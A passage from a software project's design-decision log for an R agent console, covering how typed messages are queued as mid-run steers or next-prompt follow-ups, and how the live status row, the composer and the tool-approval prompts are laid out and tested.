     Windows stdin failure carries `writer_status` (NULL while the writer runs), `writer_step`
     decoded from it, `writer_cause` (the inner gptr message, kept only as fixed text) and, for a
     size or length step, `writer_chunk_bytes` (the published chunk's size, NA when absent). Each
     parent-side publish and acknowledgement check has its own fixed message; the backpressure
     witness records step, status, cause and chunk_bytes.
- Contract-visible: a Windows stdin failure condition gains the writer fields; no section amended.
- Tests: test-proc-windows-backpressure.R ("a cold writer reads a refused chunk again and delivers
  every byte", "a chunk read that keeps failing ends at the delivery deadline", "a refused chunk is
  not read again once the mailbox fails validation", "... once the parent or target is gone", the
  cold writer step controls); test-proc-writer-runtime.R (the decoded step and chunk size, the fixed
  causes, the bootstrap size). Evidence: progress/fixes.md Task CI-75.

## D-242 - P28 steering: a steer reaches the next step boundary, a follow-up is the next prompt (2026-10-21)
- Rule: a message typed while the agent works is queued as one of two kinds, chosen per message. In
  a terminal console `type_ahead` (`"steer"`, the default, or `"follow_up"`; D-185) decides what
  Enter sends and Tab sends the other kind; in RStudio, Positron and Windows consoles and under
  TERM=dumb or ESS the setting alone decides. A draft starting with `/` or `!` is always a
  follow-up.
- Steer: held only until the first step boundary after it was sent: the response in flight ends
  without a tool call, or the last tool call of that response returns. Every steer queued before a
  boundary is delivered there, in order, each as the operator relay
  `The user sent this message while you were working: <text>` on the agent's very next request; if
  the agent was about to stop, the loop makes one more request (after_turn polls steers). A steer
  never interrupts a request or a tool and never waits for the run to end. The console reads typed
  input at `turn_end`, before the loop polls steers; keys typed during an in-process `r` tool wait
  in the terminal buffer and are read when it returns.
- Follow-up: held until the whole run ends, then sent as the next prompt after the run's status
  line, as its own run; it never joins the running run.
- No call is skipped: the response's remaining calls still run, because a provider needs a result
  for every call of a response and Codex 0.157.1 and Pi's current loop finish them (skipping would
  show the agent failures it did not cause). In manual mode each remaining call is still asked;
  `n <text>` denies it with that text, and Ctrl-C [a] stops everything.
- Shown while queued: the live row's `n queued` and, with an empty draft, the newest message as
  `↳ steer · <text>` (`follow-up` for the other kind); consoles without a live row print one
  `↳ <kind> · <text>` line. Shown at delivery: a steer as the person's line `› <text>` at the
  boundary, before the next request's output; a follow-up as `peter> <text>` at the next prompt.
- Edit and withdraw: Up on an empty draft takes back the newest undelivered message of either kind
  into the composer; Ctrl-U discards it. Nothing is lost: a steer the run could not take (it ended
  first or hit `max_turns`) is the next prompt; after an abort or an error the queued text and the
  draft are listed once and added to the console history, never sent.
- CLI routes (claude-cli, codex): the boundary is the end of the CLI's answer, often the whole run,
  so a steer behaves like an in-run follow-up and its queue line adds ` · after the CLI's answer`.
  Mid-turn delivery (Claude Code's stream-json input, Codex's app-server steer) is a later plan.
  RStudio, Positron and Windows consoles read nothing while busy: a line typed during a run steers
  only if a question reads it, else it is the next prompt.
- Amends D-185 and D-205 (their wording) and replaces IC-76's "follow-up ... is sent when the agent
  would stop" and any text that treats steering as end-of-run delivery.
- Contract-visible: IC-76 and IC-55 through 04 section 15.10; 03 section 6.2.
- Task 4: `run_take(run, "steer")` takes the whole steer FIFO, each item its own message; follow-ups
  are still taken one at a time. This replaces P06's adaptation of report 02's oracles L11-L13
  ("gptr has no 'all' mode"): steers now arrive as in Pi's `all` mode, and `loop.json` and their
  tests say so. Tests: test-agent-run.R "every steer queued during a tool call reaches the next
  request, in order (D-242)", "a steer sent during a final answer adds one request to the same run
  (D-242)", "a steer sent during the first of two calls waits for both results; no call is skipped";
  test-provider-transform.R "two relays after the tool results serialise in each native adapter
  (D-242)"; test-agent-loop.R L11-L13.
- Task 5: `queue_update` names its item (`op` `add`, `take` or `withdraw`, `which`, the redacted
  `text`, `source`) besides the counts, one event per item; `session_unqueue(s, which)` takes back
  the newest user item for the console's Up and Task 15's leftovers. Tests: test-session-object.R
  "queue_update names the item it adds ...", "session_unqueue() takes back the newest user item and
  emits withdraw (D-242)", "session_unqueue() returns NULL on an empty queue and emits nothing", "a
  replayed block's notes take back queued items with one withdraw each (D-242)"; test-agent-run.R
  "queue_update names each item the run takes, after it left the queue (D-242)".
- Task 7: `builtin_console` hooks `turn_end`, which after_turn emits just before it polls steers;
  the hook runs `console_typed()`, which queues through `policy_enqueue()` (and that flushes), so a
  line typed before a step boundary (also during an in-process tool, when R reads nothing) reaches
  it without the 0.1 s typing task ticking first. `console_typed()` now checks `repl_terminal()`
  itself, so outside a terminal REPL it reads nothing. Contract-visible: 04 section 7.14. Tests:
  test-console-typing.R "a line typed during a tool reaches the request right after its result
  (D-242)". Review fix: the hook's own `policy_flush()` was dropped; it did nothing, as items held
  while a tool ran are flushed at its `tool_execution_end`.
- Task 13: queueing prints one dim line at column 0 in every class for now, `↳ steer · <text>` or
  `↳ follow-up · <text>` (ASCII `-> steer - <text>`; a CLI route's steer adds
  ` · after the CLI's answer`), escaped, wrapped with later rows under the text and cut to three
  rows ending in `…`, in place of the notices `[gptr] steering: ...` and
  `[gptr] follow-up queued: ...`; the pause menu's [s] and [f] print the same line.
  `builtin_console` hooks `queue_update`: a user's item that a foreground run takes is the person's
  line `› <text>` at column 0, whole, on the band where it is known (`console_style()$band`; Task 25
  adds the probe), at the boundary and before the next request's output, a block of its own. A
  follow-up the run still takes (until Task 14) shows the same way. Contract-visible: 04
  sections 7.14 and 15.10 (IC-76); 03 section 6.17. Tests: test-console-typing.R "a delivered steer
  is the person's line at its boundary, before the next text (D-242)", "the person's line is on the
  band; a queue line is dim and cut to one row (D-245)", the CLI, follow-up and question-order cases
  and both pty cases; test-console-interrupt.R "steer and follow-up queue the text with source
  pause_menu (IC-55)".
- Task 14: in the REPL a follow-up is the next prompt. While a prompt of a REPL that is not piped
  runs, `policy_enqueue()` holds a follow-up (a typed line under `type_ahead = "follow_up"`, a line
  a question reads past, the pause menu's [f]), and any text starting with `/` or `!` (the pause
  menu's [s] too, as D-242 says a `/` or `!` draft is never a steer), in the reader's `typed` lines
  with the held `/command` and `!code` lines, in the order typed; after the run's status line the
  REPL sends each as its own run, echoed at its prompt. Outside it (`peter("...")` paused with
  Ctrl-C, `.stdin`, `jsonl`) a follow-up keeps the session's FIFO. Task 13's person's line for a
  follow-up the run takes now shows only there. Contract-visible: 04 section 15.10 (IC-76); 03
  sections 6.2 and 6.17. Tests: test-console-typing.R "type_ahead = 'follow_up' sends the line as
  the next prompt, its own run (D-242)", "follow-ups wait with the /commands and !code typed around
  them, in order (D-242)", "the pause menu's [f] in the REPL is the next prompt; a /, ! draft never
  steers".
- Task 15: nothing queued is lost. At the end of a foreground run the console's `agent_end` hook
  (`console_queue_left()`) settles what the person queued and the run did not take: after status
  `idle` or `max_turns` the user steers still queued (`session_unqueue()`) or held while a tool ran
  are the next prompts of the REPL whose prompt runs, after its held lines (elsewhere they stay
  queued for the session's next run); after any other end (an abort, an error, a block, the budget)
  nothing is sent, and the user items the abort dropped, the steers still queued, the items held and
  the REPL's held lines go to the console history, listed once as
  `[gptr] kept in history (↑): '<a>', '<b>'`, replacing `[gptr] dropped typed lines` and
  `[gptr] dropped queued
  messages`. Follow-ups still in the session's FIFO (outside the REPL) stay queued after an error.
  The draft joins the list once the composer holds it (Task 20). The console's `session_unqueue()`
  call is a contract edge of the layering test. Contract-visible: 04 section 15.10 (IC-76); 03
  sections 6.2 (also: the pause menu writes to stdout) and 6.17. Tests: test-console-typing.R "a
  steer a run at max_turns did not take is the next prompt, run 2's user message", "an abort sends
  nothing queued: it goes to the history, listed once (D-242)", "after an error the queued steer is
  kept in the history, not sent with the next prompt", "Ctrl-C at an approval prompt aborts the run
  and keeps the held lines in the history"; test-console-interrupt.R "a steer typed in a tool and
  then aborted is kept in the history, never sent later".
- Review fixes of Tasks 8-15 (2026-10-21):
  - A held `/command` or `!code` line shows as a follow-up, `↳ follow-up · <line>`, in the order
    typed (a `!code` line with the lines that continue it as one entry), in place of
    `[gptr] after this answer: '<line>'`. Typed, it had kept the old notice while the same line from
    the pause menu, and a typed follow-up, showed the queue line, though all wait in the same list
    for the next prompt. Contract-visible: 04 section 15.10 IC-75 and IC-76, 03 section 6.17. Tests:
    test-console-typing.R "/commands and !code typed during a run run after the answer; text still
    steers", "follow-ups wait with the /commands and !code typed around them, in order (D-242)", "a
    held !code line keeps the lines that complete it, also from a later batch", "Ctrl-C at an
    approval prompt aborts the run and keeps the held lines in the history"; test-console-ui.R
    "during a run a !code or /command line typed before a question waits for the prompt".
  - Task 15's settling applies in an interactive R only. `console_queue_left()` ran at the end of
    every foreground run, also under Rscript: after an error it took an `api_user` steer
    (`gptr_steer()` from a timer) off the queue and printed `[gptr] kept in history (↑): ...`,
    though `utils::timestamp()` does nothing there, so the steer was lost while the notice said it
    was kept, and an abort listed its dropped items the same way. Now it returns at once outside an
    interactive R (`gptr_is_interactive()`), and the queue stays as the run left it, for the
    session's next run. Contract-visible: 04 section 15.10 IC-76, 03 section 6.2. Tests:
    test-console-interrupt.R "outside an interactive R a steer the run did not take stays queued,
    unlisted (D-242)"; the Task 15 tests now run in a mocked interactive R.
  - After an abort the status line says `aborted` once: `policy_abort()`'s
    `[gptr] aborted; the session is kept.` is printed only where no status line said it (verbosity
    0, or no run in the foreground), and the kept list follows the status line, before the blank row
    that precedes the prompt (the run's `agent_end` writes that gap last). Before, the kept list sat
    between the status line and the notice, directly over the prompt. Contract-visible: 04
    section 15.10 IC-76. Tests: test-console-typing.R "an abort's status line says aborted once; the
    kept list follows it, then a blank row".
- Steering review fixes (2026-10-22):
  - A steer sent before a deferred prompt runs joins it. `peter(.run = FALSE)` queues its prompt as
    a follow-up, and `run_initial_input()` took the steers first, so `gptr_steer(s, "...")` then
    `gptr_wait(s)` opened the run with the bare steer (in the audit's live run the model asked what
    it should round) and the prompt came second, as its own request; the record skipped the turn's
    first user message, the steer, and wrote the prompt as `## Follow-up:`. A deferred prompt has no
    step boundary before it, so the steer belongs after it. The older queue head now opens a run
    started without input, by the items' `t`; the steers go first when one is older (a leftover
    steer) or the follow-up has no `t`. The steer joins the first request at the loop's start poll,
    and the record writes it as `## Steer:`; `doc_turn_body()` is unchanged. Contract-visible: 04
    section 15.10 IC-55. Tests: test-gptr-sdk.R "a steer sent before a deferred prompt runs joins
    it, recorded (steering review)", "a deferred prompt run alone records no follow-up line
    (steering review)"; test-agent-run.R "a steer older than every follow-up still opens a run
    without input (steering review)".
  - A pause the code continues from is not reported to the model as an interrupt.
    `eval_on_interrupt()`, the evaluator's innermost calling handler, pushed the `interrupt` event
    before the pause menu answered, so after s, f, c or b the `r` call ran to its end and the person
    saw its normal result while the model read
    `[interrupted by the user after N s; side effects may have occurred]` before the steer relay (an
    invitation to rerun finished code), and the session JSONL kept it. The handler now flushes and
    notes the time only; the event and `interrupted_after` are written where the interrupt ends the
    evaluation, `eval_interrupted()` outside a run. In a run an abort unwinds past the result, and
    `tool_interrupted()` writes the call's `Interrupted after N s; side effects may have occurred.`
    as before. Contract-visible: 04 section 5.8 (`interrupted_after`). Tests: test-eval-core.R "a
    resumed interrupt is not reported; one that ends the code is (steering review)";
    test-console-interrupt.R "an r call the pause menu resumed returns its output, then the steer
    (steering review)".
  - The pause menu's [b] keeps what the REPL held in the history, and a prompt to the background run
    says it steers. [b] ends no run in the foreground, so `console_queue_left()` never settled the
    REPL's held lines: after it the reader sent each held follow-up as a new prompt, which
    `route_continue()` turned into a silent steer of the running session (a Tab follow-up joined the
    run, which a follow-up never does), and every later prompt did the same with no line.
    `console_background_settle()` now lists the held lines and the draft once as kept in the
    history, as an abort does, after the `running in the background` row; and `repl_turn()` writes
    `↳ steer · <text>` once such a prompt is sent. No `/wait` command: `gptr_wait()` brings the run
    back. Contract-visible: 04 section 15.10 IC-76. Tests: test-console-interrupt.R "[b] keeps the
    REPL's held lines and draft in the history, not sent (steering review)"; test-console-repl.R "a
    prompt to a session that runs, in the background, says it steers (steering review)".
  - The queue refuses a blank steer. `gptr_steer(s, "   ")`, a pipe of whitespace into a running
    session and `ctx$send()` queued it (`check_string()` takes whitespace), so the model read
    `The user sent this message
    while you were working: ` and the record wrote `## Steer: `; the console already refused it. Now
    `session_enqueue()` refuses blank text unless the item carries attachments (the gateway's
    deferred prompt and `bg_park_session()`'s re-queue keep them). Contract-visible: 04
    section 15.10 IC-55. Tests: test-session-object.R "session_enqueue() refuses blank text unless
    it has attachments (steering review)"; test-gptr-sdk.R "a blank steer is refused by gptr_steer()
    and by a pipe into a running session".
- Task 27 (documentation): `?peter` (the console table, the two kinds and their keys, the CLI-route
  and IDE console limits, `insert_matching`, `stty sane`), `/help`'s keys, the interactive-console
  vignette, the README, the NEWS console bullets and the configuration vignette's `type_ahead` row
  say D-242..D-245 as built; these four entries are final. Tests: test-console-commands.R "/help
  lists the commands and the input syntax".
- Review fixes of Tasks 22-27 (2026-10-23): `/help`'s keys follow the console as the banner's do:
  Enter, Tab's follow-up and Up only where a composer reads keys (class T), Tab's completion only
  where the REPL completes (`! or /` in RStudio), and its last line says what a line typed while
  peter works does there (the next prompt; queued as `type_ahead` says under TERM=dumb; Positron the
  banner's line); the commands, input and keys lists share one description column. RStudio's `/help`
  promised Up and `@` completion, Positron's that a typed line is the next prompt. Contract-visible:
  03 section 6.17. Tests: test-console-commands.R "/help lists the commands and the input syntax",
  "/help's keys follow the console, as the banner does (review of Tasks 22-27)", "in the console
  margin command output wraps inside it; listings fit its width".
- Live dogfood fixes (Task 28, 2026-10-23): Task 29: what the person typed, steers included, is
  recorded also when a sourced script started the console. Its turns were located in that script, as
  calls nested in it, so a bound transcript got none of them; the REPL now marks its gateway calls
  `gptr_console` and P15's locator runs no finder for them (also an `Rscript` file and the editor's
  buffer). Contract-visible: 04 IC-49. Tests: test-console-repl.R "a console turn is recorded in the
  transcript also when a script started the console".
- Live dogfood fixes (Task 28, 2026-10-23): Task 37: a message Up takes back writes
  `↳ taken back · <text>` where its queue line shows, by that line's rule (while a T console's live
  row is up, a CLI route's steer). On claude-cli and codex (S4)
  `↳ steer · s2: cylinders · after the CLI's answer` stayed in the scrollback above the edited
  steer's line, though `cylinders` was withdrawn and never sent. Contract-visible: 04 section 15.10
  IC-76. Tests: test-console-typing.R "a CLI route's steer taken back says so under its printed line
  (Task 37)".
- Final visual loop, round 3 (2026-10-24): Task 76: every transcript file opens with the replay note
  and `library(gptr)` (`doc_transcript_preamble()`, also from `doc_transcript_append()`), whatever
  its first block; while a session runs in the background its block is written when the run ends, so
  the console's direct R and command lines for it wait in its live handle (`doc_console_append()`)
  until `doc_on_agent_end()` has written the block. A record whose first block was `!x = 1` had no
  `library(gptr)` before `peter()`, so `source()` failed, and after [b] the lines typed meanwhile,
  `/exit` among them, came before the run's block, or were the whole record until the run ended at
  R's prompt. Contract-visible: 04 IC-49, section 11.5 (the transcript row). Tests:
  test-doc-replay.R "direct R lines and slash commands of the console enter the transcript", "what
  the console records while its session runs in the background follows its block"; test-doc-io.R
  (the appends' preamble).

## D-243 - P28 the composer, the live row and questions (2026-10-21)
- Rule (P28 Tasks 2, 3, 12, 16-21): character mode in ANSI terminals, one live bottom row for
  status, queue and the draft; a question drains typed-ahead input, waits for typing to pause and
  keeps the draft; stale lines are queued and invalid answers kept; approvals ask under the call
  they gate. Amends D-184, D-188 and D-222's layout; D-221 stays for terminals without ANSI.
- Tests so far (Task 2): test-console-typing.R "console_typed_split() marks a last line without a
  line end as partial", "a question drains fd 0 first: lines steer, a partial line is kept in the
  history", "a terminal: a question never takes the line typed ahead of it (P28 B, C, H)".
- Task 3: a stale line is queued during a run, else kept in the history; a paste and an invalid
  approval answer are kept in the history. `readline_answer()` is in L0, so the console passes the
  routing as a `keep` callback (`console_typed_ahead()`, 03 section 2.2); `console_history_add()`
  moved to `utils-options.R`; a secret keeps nothing. Tests: test-console-ui.R "lines typed or
  pasted before the approval prompt never answer it (IC-75)", "during a run a line typed before the
  approval prompt is queued, then it asks again", "a block pasted at the approval prompt never
  answers it nor steers (IC-75)", "invalid answers are explained and kept; five end in a refusal the
  model is told", "a long invalid answer's notice wraps inside the width (P28 B, E, F)";
  test-console-typing.R "a terminal: a line arriving just as a question is drawn steers the run (P28
  D)".
- Task 6: the permission request record carries `tool_call_id` (a nested member call its own
  `<outer id>/<k>`), so Task 12 attaches an approval to the call line the console printed; matching
  on name and input fails for parallel, nested and sub-agent calls. Contract-visible: 04
  section 7.11. Tests: test-agent-dispatch.R "the request record carries the call id; a nested
  member call its own".
- Task 12: approvals ask under the call they gate. The console keeps the session and call ids of the
  last call line it printed, and an approval prints the call line (`▎ r  x = 1`, strip red, name
  bold) only when they are not its own: the audit's duplicated call (`● r  zz = 1`, then `r  zz = 1`
  above the question) is gone, while a background ask, a nested member call in `r` code and a
  sub-agent's call still show what they gate. The question replaces
  `allow? [y]es / [a]lways / [n]o / [?]`:
  `? Allow r?  y yes · a always (session) · p always (project) · n no · ? more` (`?` blue, keys
  bold, words dim; `p` is now shown; it wraps between options, a key never apart from its words),
  and a sub-agent's ask reads `? sub-agent a: allow r?` (the call line no longer carries
  `sub-agent a > `). Every console question reads its answer after `› ` (ASCII `> `) at column 0;
  choices and inputs take the same frame (`? <title>` bold, details dim, `    1  dplyr` with the
  number bold, a dim `Choose a number, ...` hint replacing `Choose (...): `; an input's dim
  `Enter = <default>` replacing `[default]: `), so the OAuth inputs drop their trailing `: `. A
  remembered answer adds `    allowed <rule> for this session` (or `project`), dim: the plan's
  `allowed r for this session` would have read as every `r` call being allowed, while only the
  suggested rule is (plan amended). `a` or `p` with no rule says `a and p are not offered: <why>`,
  and the invalid-answer hint names `y, a, p or n`. A question and the tool block it is asked in are
  one block, so no blank line separates a call, its ask and its result lines; questions drawn inside
  an evaluation take the console's colours, as Task 11's sub-agent lines do. Contract-visible: 04
  section 15.10 IC-77, 03 sections 6.8.3, 6.17 and NS-1 (section 10.1). Tests: test-console-ui.R "an
  approval asks under the call it gates; a call not shown is printed (D-243)", "the question line
  names the keys, a and p only with a rule, and wraps (D-243)", "questions share one frame: ? and
  the title, numbered choices, a dim hint, the chevron", "a remembered answer adds one dim line
  naming the rule and its scope (D-243)".
- Review fixes of Tasks 2-7 (2026-10-21):
  - A console history entry of several lines that is not a `"""` block or a fence is added as a
    `"""` block (`console_history_add()`), so Up then Enter sends a block pasted at a question, or
    at the prompt, back as one input; before, each of its lines was its own prompt. Tests:
    test-console-repl.R "a history entry of several lines is a """ block, so Up then Enter sends one
    prompt"; test-console-typing.R "a macOS terminal: a block pasted at a question comes back as one
    prompt".
  - The partial line a question's drain keeps is quoted, as every queue notice quotes its text, and
    no position is promised: `[gptr] kept in history (↑): '<line>'`, Task 15's form. The arrow is
    `Up` where the output is not UTF-8, never cli's `^`, which reads as Ctrl
    (`console_symbols()$up`, Task 8's table). Tests: test-console-typing.R "a question drains fd 0
    first: lines steer, a partial line is kept in the history", "a terminal: a question never takes
    the line typed ahead of it (P28 B, C, H)".
  - `gptr.history` decides every console history add, as it does for the REPL's own inputs:
    `console_history_add()` returns TRUE only when it added (the drained partial line, a line a
    question reads past, a pasted block, an invalid approval answer, the prompt `/undo` takes back).
    A notice says `(kept in history)` only then; the drained line is otherwise quoted as
    `[gptr] not kept (gptr.history is off): '<line>'`, so the person can retype it. Tasks 2 and 3
    had added these lines whatever the option said. Tests: test-console-repl.R "gptr.history decides
    whether console_history_add() adds; it never fails (D-243)"; test-console-ui.R "with
    gptr.history off nothing is kept and no notice says it was (D-243)"; test-console-typing.R "a
    question drains fd 0 first: lines steer, a partial line is kept in the history".
  - An invalid approval answer is quoted on one row and the hint follows on its own, with the
    prompt's letters and the feedback form:
    `Type y, a or n (n <text> says what to do instead), or ?.` (`y or n` without a rule). Task 3 had
    named a `p` the prompt never shows and dropped the feedback form, the one hint that feedback can
    be given. An empty answer, the usual end of a collision after the drain, gets the hint alone,
    not `Not an answer: ''`, and still counts toward the 5 tries. The notices wrap at the approval
    rows' width (inside the console margin, D-186). Tests: test-console-ui.R "invalid answers are
    explained and kept; five end in a refusal the model is told", "a long invalid answer's notice
    wraps inside the approval's width (P28 B, E, F)".
  - A line a question reads past during a run is routed as `console_typed()` routes typed lines,
    through the one function both now call (`console_typed_route()`): a `/command` or `!code` line,
    or one continuing held code, waits in the reader for the next prompt
    (`[gptr] after this answer: '<line>'`) and is never a steer, as D-242 says of a draft starting
    with `/` or `!`. Task 3 queued it as a steer, so in IDE consoles, and in a terminal between the
    drain and the question's `readline()`, `/exit` or `!rm(x)` went to the agent as an instruction.
    Tests: test-console-ui.R "during a run a !code or /command line typed before a question waits
    for the prompt".
- Review fixes of Tasks 8-15 (2026-10-21):
  - The approval's keys are a row of their own under the question's text: `  ? Allow edit?`, then
    `    y yes · a always (session) · p always (project) · n no · ? more` (68 columns whatever the
    tool or who asks). On the question's row they took 80 columns for `edit` and wrapped at 80
    columns for every tool name of 4 characters or more and every sub-agent ask, leaving a dangling
    ` ·` and a bold `? more` under the blue `?`, which read as a second question. Contract-visible:
    04 section 15.10 IC-77, 03 section 6.8.3 and NS-1 (section 10.1). Tests: test-console-ui.R "the
    keys are a row under the question, a and p only with a rule (D-243)".
  - Every part of a console question word-wraps under its own text at the approval rows' width
    (`ui_width()`): the title's later rows at column 4, a choice's under its label, details at
    column 4, the hint at column 2. Task 12 wrote the title and the choices whole, so the terminal
    broke an agent's question (usually longer than a row) mid-word at column 80 and went on at
    column 0. Contract-visible: 04 section 15.10 IC-77, 03 section 6.8.3. Tests: test-console-ui.R
    "a long title, choice, detail or hint wraps under its own text (D-243)".
  - The rest of the approval block takes the same style: the flagged rows and `asks in every mode:`
    are dim at column 4 (they were ink at column 5, later flagged rows at column 14), and the `?`
    detail view lists the keys as the question does, `    y  yes` with the key bold and its words
    dim, in place of `  [y] yes`, a second notation for the same keys. It leaves out its code fence
    when the call line just above showed the code whole (the fence repeated, unhighlighted, what was
    highlighted above); the RStudio dialog keeps it, its text stripped of SGR. Contract-visible: 04
    section 15.10 IC-77, 03 sections 6.8.3 and 6.17. Tests: test-console-ui.R "the detail view's
    keys read as the question's; it skips a fence shown above (D-243)", "flagged calls fit one per
    line, highest level first, at most 5 (#33)".
  - An approval names the tool as the console's call line does: one helper, `console_tool_name()`,
    gives an MCP tool as `server/tool` in the call line, the question and the detail view, and an
    MCP call's arguments are dim there too. The approval had its own copy of the call line, from the
    raw name, so gptr's MCP client tools read `▎ github/create_issue  {...}` when the call started
    and `▎ mcp__github__create_issue  {...}` and `? Allow mcp__github__create_issue?` when it was
    asked. Contract-visible: 04 section 15.10 IC-77. Tests: test-console-ui.R "the keys are a row
    under the question, a and p only with a rule (D-243)".
- Visual review fixes (2026-10-21; screenshots of 0ee69a0 in Terminal.app, tmux, VS Code, RStudio,
  Positron, R.app and the degraded modes):
  - A question's hint (`Choose a number, ...`, an input's `Enter = <default>`) is at column 4 under
    the title's text, with the details, choices and the approval's keys: at column 2, under the `?`,
    it read as a new item. Contract-visible: 04 section 15.10 IC-77. Tests: test-console-ui.R
    "questions share one frame: ? and the title, numbered choices, a dim hint, the chevron", "a long
    title, choice, detail or hint wraps under its own text (D-243)".
  - Positron's console is an L console with the pause menu: under ark `.Platform$GUI` is `X11` and
    stdin is a tty, so `front_end()` said `vscode` and the console got the terminal class (an fd-0
    typing task, stty on ark's tty, terminal hints), while what the person typed during a run piled
    up in Positron's own input and ran as R code after `peter()` returned. `front_end()` now knows
    ark by its `tools:positron` environment, `repl_terminal()` is FALSE there, the pause menu is
    offered (it resumes there) and the key named is Ctrl-C, which reaches R. Contract-visible: 04
    section 5 (`front_end()`) and IC-76's scope; `?peter` and the interactive-console vignette.
    Tests: test-utils-options.R "an IDE's terminal tab is a terminal: inherited IDE variables count
    only without a tty"; test-console-interrupt.R "Positron's console is no terminal REPL and offers
    the pause menu (visual review)"; test-console-render.R "the interrupt key follows the front
    end".
  - The invalid-answer hint of an approval names the question,
    `  Allow r? Type y, a, p or n (...), or ?.` (`ui_permission_question()`, shared with the
    question row): in RStudio and R.app a draft left on the input line when the approval appeared
    turned `y` into `and label the axesy`, and after a few notices the question had scrolled away.
    Two parts of that finding are not taken: a guess that an answer ending in a key after other text
    is a leftover draft (`okay`, `maybe` end in `y` too; the notice already quotes the line), and
    empty answers leaving the 5 tries (they bound a question that reads nothing but empty lines).
    Contract-visible: 04 section 15.10 IC-77. Tests: test-console-ui.R "invalid answers are
    explained and kept; five end in a refusal the model is told", "a long invalid answer's notice
    wraps inside the approval's width (P28 B, E, F)".
  - A console question drains fd 0 just before it reads (`ui_console_read()`), after its rows:
    drained before them (`console_before_message(kind = "prompt")`), the queue lines and the kept
    line sat between a call's code and the flagged rows of its ask, splitting the block Task 12 made
    one. They now sit under the question and its keys, right above `› `. Task 19 adds its T-class
    wait before the rows. Contract-visible: 04 section 15.10 IC-76, 03 section 6.17. Tests:
    test-console-typing.R "a question drains fd 0 before it reads: lines steer, a partial line is
    kept", "a line typed during a tool steers when the next call's question follows it", the pty
    case B.
  - A line a question reads past (IC-75; in RStudio and R.app every line typed during a run) is
    shown once: the console echoes it after the question's chevron, and its queue line says
    `↳ steer · not an answer` (the kind, and that it was not taken as the answer) instead of
    repeating it; it shows again as the person's line when it is delivered. RStudio showed it three
    times, the first directly under `? Allow r?`, where it read as the answer. Re-printing the
    question under the queue line (the same finding's other proposal) is not taken: it would double
    the question's rows for every such line, and the question stays two rows above.
    Contract-visible: 04 section 15.10 IC-76. Tests: test-console-ui.R "during a run a line typed
    before the approval prompt is queued, then it asks again", "during a run a !code or /command
    line typed before a question waits for the prompt".
- Task 16: the composer's key machine, pure (`console_compose()` and `console_trigger()` in the new
  `console-input.R`; Tasks 18-21 feed it the keys). A read batch sends at most one message, so it
  returns one action, not a list. A newline in a batch ends what DEL, Ctrl-U and Ctrl-W reach, so
  keys typed after Enter within one 50 ms poll never edit the sent text; Tab and Up act only as a
  batch of their own (elsewhere Tab is text and Up is dropped), and a blank message is not sent. The
  trigger rule is `console_trigger()`, which Task 22's completer reuses, so Tab on a trigger word
  without a match (`@zz`, `/status`) does nothing and never queues it. Contract-visible: 04
  section 15.10 IC-76, 03 section 3.2. Tests: test-console-input.R "printable text is added at the
  draft's end; DEL, BS, Ctrl-U and Ctrl-W edit it", "a key is one character: UTF-8 and wide
  characters", "cursor keys and other sequences are dropped up to their final byte", "an escape
  sequence cut short is held for 50 ms, then dropped", "Up on an empty draft takes back; only as a
  batch of its own", "Enter sends the draft; a batch holding newlines is one message (the paste
  rule)", "/ and ! drafts are follow-ups, whatever the key", "Tab completes a trigger word and never
  queues it; other drafts go as the other kind".
- Task 17: one live row replaces the waiting row (`console_spinner()` and its
  `thinking (Ns, Ctrl-C to steer or
  stop)`; D-186's waiting row). `console_live()` (in `console-input.R`) draws
  `▌ <state> <elapsed>[ · n queued][ ·
  question waiting]` at column 0 under the transcript's last row, the block blue and the words dim,
  ending `· ctrl-c pauses` where the pause menu is offered and `· esc stops` in RStudio, R.app and
  Rgui; Task 18's composer adds the draft or the keys. It stays from a run's first request to its
  end, through the answer's rows: every console write clears it and redraws it after a whole line
  (`gptr_message_write()`, which holds it in `the$live_row`). The state word follows the run
  (thinking, the running tool's name, `sub-agent a`), the time is the run's, and `n queued` counts
  the person's messages waiting. The row is no block, so `console_gap()` lost its waiting kind: a
  block writes the blank it owes on the cleared row, and tool blocks of consecutive requests still
  group. Where `\033[K` does not end the line (R.app, Rgui, TERM=dumb, and Positron, whose console
  erases by writing spaces) the row is padded, and the first write ends it until the run next waits,
  so its spaces trail only the row that replaces it; RStudio erases with `\033[K` (visual review:
  about 57 trailing spaces on each RStudio row that replaced the waiting row; none now). Positron
  was first given `\033[K` too, and its transcript then had 32 rows ending in spaces (7 before).
  Questions and launched processes clear it (`console_before_message()`); notices, queue lines and
  sub-agent lines no longer hide it. `console_class()` decides T, D, L and P by capability, and
  `repl_terminal()` is a T or D console's REPL: radian, which owns its tty, is L there (the plan's
  class table), so typed lines are no longer read from fd 0 under radian; they are radian's next
  input. Not interactive (P) draws no row. Contract-visible: 04 sections 7.14 and 15.10 IC-82, 03
  sections 2.2 rule 5 and 6.17. Tests: test-console-input.R "the live row says what the run does,
  its queue and the person's draft (D-243)", "the live row's block is the agent's blue, its words
  dim and the draft ink (D-243)", "the live row is drawn with \r and erased to the line end, or
  padded (D-243)", "a console write clears the live row and redraws it after its whole lines
  (D-243)", "console_class() decides the console's class by capability (D-243)"; test-console-wait.R
  "the live row replaces the old waiting text, at column 0 (D-243)", "the live row is drawn at once
  and stays under the rows of an answer (D-243)", "where the live row is padded, the first whole row
  ends it until the next wait (D-245)", "Rscript and other non-interactive R draw no live row (class
  P)"; test-console-spinner-gui.R and test-console-spinner-width.R (the live row's bytes per front
  end and width).
- Task 18: in a T console the person types while the agent works. A prompt call sets character mode
  (`tty_call()`: `stty -icanon -echo -iexten min 1 time 0`, isig and opost on), restored on return,
  error and interrupt and, by a finalizer, at `q()`; questions read with the saved modes. Every 0.05
  s the keys go to the composer (`console_keys()`), whose draft is on the live row: Enter queues it
  as `type_ahead` says, Tab as the other kind, and Up on an empty draft takes back the newest
  message waiting. Across the two kinds the newest is of the kind the composer sent last, as the
  reader's lines, where follow-ups wait, keep no send time: the message just sent is always the one
  taken, and only a further Up after a mixed sequence may take an older message first. While the row
  shows, no `↳` queue line is printed (the row is the queue view), so a CLI route's
  ` · after the CLI's answer` shows only where the row is not up. A question's drain gives what
  waits to the composer: a partial line typed before an approval stays the draft, where Task 2 kept
  it in the history. A draft left when the REPL returns to its prompt goes to the history, listed
  after the status line (Task 21 continues it at the prompt), and after an abort it joins the kept
  list, which the plan had left to Task 20. D consoles keep D-221 (`-echo`, whole lines).
  Contract-visible: 04 sections 7.1 (`tty_call()`, `tty_restore()`, `gptr_readline()`), 11.2
  (`type_ahead`) and 15.10 IC-76, 03 section 6.17. Tests: test-console-typing.R "a T console's call
